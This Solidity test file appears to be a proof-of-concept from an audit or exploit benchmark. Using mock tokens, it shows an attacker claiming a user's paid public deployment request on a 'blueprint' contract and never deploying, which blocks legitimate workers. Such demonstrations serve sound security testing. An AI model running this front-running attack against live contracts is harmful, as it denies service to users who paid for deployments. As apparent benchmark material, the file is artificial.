// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L06_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant WORKER = address(0xC0FFEE);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayments();
        _fundUser();

        // Baseline: a fresh public request can be claimed by a legitimate worker.
        bytes32 pidA = keccak256("projA");
        bytes32 reqA = _createPublicRequest(pidA);
        vm.prank(WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), _claimData(pidA, reqA));

        // Attack: user creates a fresh paid public request (dummy private worker);
        // attacker grabs it as worker and never deploys.
        bytes32 pidB = keccak256("projB");
        bytes32 reqB = _createPaidPublicRequest(pidB);

        vm.prank(ATTACKER);
        (bool claimed,) = address(blueprint).call(_claimData(pidB, reqB));
        assertTrue(claimed, "attacker claim failed");

        (, address w) = blueprint.requestDeploymentStatus(reqB);
        assertEq(w, ATTACKER, "attacker is not the worker");

        // After attack: legitimate worker can no longer claim the fresh request.
        vm.prank(WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), _claimData(pidB, reqB));

        assertTrue(okBefore, "baseline claim failed");
        assertFalse(okAfter, "attacker did not block worker claim");
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundUser() private {
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPublicRequest(bytes32 pid) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createProjectIDAndPrivateDeploymentRequest(pid, "proposal", dummyAddress, "url");
    }

    function _createPaidPublicRequest(bytes32 pid) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(pid, "proposal", dummyAddress, "url", address(mockToken));
    }
}
